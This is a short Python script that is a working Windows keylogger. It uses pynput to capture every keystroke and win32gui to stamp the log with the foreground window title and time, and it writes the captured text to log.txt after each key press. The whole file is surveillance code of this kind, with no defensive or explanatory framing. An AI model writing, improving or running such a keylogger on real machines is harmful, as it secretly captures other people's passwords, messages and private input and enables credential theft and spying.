from pynput.keyboard import Listener, Key
from datetime import datetime
import win32gui

log = ""
current_window = ""

def get_window():
    return win32gui.GetWindowText(win32gui.GetForegroundWindow())

def log_key(key):
    global log, current_window

    new_window = get_window()

    # Only log window change once
    if new_window != current_window:
        current_window = new_window
        log += f"\n\n[{current_window}] - {datetime.now()}\n"

    try:
        log += key.char if key.char else ""
    except AttributeError:
        if key == Key.space:
            log += " "
        elif key == Key.enter:
            log += "\n"
        elif key == Key.backspace:
            log = log[:-1]
        else:
            pass

    with open("log.txt", "w", encoding="utf-8") as f:
        f.write(log)

with Listener(on_press=log_key) as listener:
    listener.join()